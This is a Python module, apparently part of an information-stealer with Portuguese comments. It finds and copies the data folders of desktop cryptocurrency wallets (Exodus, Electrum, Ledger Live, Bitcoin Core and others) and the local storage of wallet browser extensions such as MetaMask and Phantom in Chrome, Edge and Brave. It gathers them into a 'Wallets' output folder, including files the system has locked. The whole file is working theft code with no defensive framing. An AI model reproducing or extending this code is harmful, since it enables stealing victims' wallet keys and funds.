"""Wallets desktop + extensões de carteira."""

import os

from .util import copy_locked, log

ROAMING = os.environ.get("APPDATA", "")
LOCAL = os.environ.get("LOCALAPPDATA", "")

DESKTOP = {
    "Exodus": os.path.join(ROAMING, "Exodus", "exodus.wallet"),
    "Electrum": os.path.join(ROAMING, "Electrum", "wallets"),
    "Atomic": os.path.join(ROAMING, "atomic", "Local Storage", "leveldb"),
    "Coinomi": os.path.join(ROAMING, "Coinomi", "Coinomi", "wallets"),
    "Ledger Live": os.path.join(ROAMING, "Ledger Live"),
    "Trezor Suite": os.path.join(ROAMING, "@trezor", "suite-desktop"),
    "Wasabi": os.path.join(ROAMING, "WalletWasabi", "Client", "Wallets"),
    "Monero": os.path.join(ROAMING, "bitmonero"),
    "Bitcoin Core": os.path.join(ROAMING, "Bitcoin", "wallets"),
    "Binance": os.path.join(ROAMING, "Binance"),
}

EXT_ROOT = {
    os.path.join(LOCAL, r"Google\Chrome\User Data"): "Chrome",
    os.path.join(LOCAL, r"Microsoft\Edge\User Data"): "Edge",
    os.path.join(LOCAL, r"BraveSoftware\Brave-Browser\User Data"): "Brave",
}

EXTENSIONS = {
    "nkbihfbeogaeaoehlefnkodbefgpgknn": "MetaMask",
    "ejbalbakoplchlghecdalmeeeajnimhm": "MetaMask-flip",
    "bfnaelmomeimhlpmgjnjophhpkkoljpa": "Phantom",
    "aeachknmefphepccionboohckonoeemg": "Coin98",
    "hnfanknocfeofbddgcijnmhnfnkdnaad": "Coinbase",
    "fhbohimaelbohpjbbldcngcnapndodjp": "Binance",
    "egjidjbpglichdcondbcbdnbeeppgdph": "Trust",
    "iblokdlgekdjophgeonbpfblcgnbjpk": "MathWallet",
    "acmacodkjbdgmoleebolmdjonilkdbch": "Rabby",
    "jiidiaalihmmhddjgbnbgdfflehlfjmh": "TronLink",
}


def _copy_tree(src: str, dst: str, limit=200) -> None:
    if not os.path.exists(src):
        return
    if os.path.isfile(src):
        copy_locked(src, dst)
        return
    n = 0
    for root, dirs, files in os.walk(src):
        dirs[:] = [d for d in dirs if d not in ("Cache", "Code Cache", "GPUCache", "logs")]
        for f in files:
            if n >= limit:
                return
            s = os.path.join(root, f)
            rel = os.path.relpath(s, src)
            try:
                copy_locked(s, os.path.join(dst, rel))
                n += 1
            except Exception:
                pass


def grab(out: str) -> None:
    base = os.path.join(out, "Wallets")
    for name, path in DESKTOP.items():
        if os.path.exists(path):
            _copy_tree(path, os.path.join(base, name.replace(" ", "_")))
            log(f"+ wallet {name}")

    for root, label in EXT_ROOT.items():
        if not os.path.isdir(root):
            continue
        for prof in os.listdir(root):
            p = os.path.join(root, prof)
            if not os.path.isdir(p):
                continue
            for ext_id, ext_name in EXTENSIONS.items():
                for sub in ("Local Extension Settings", "IndexedDB", "Local Storage"):
                    src = os.path.join(p, sub, ext_id)
                    if os.path.isdir(src):
                        _copy_tree(
                            src, os.path.join(base, f"{label}_{ext_name}_{prof}", sub.split()[0])
                        )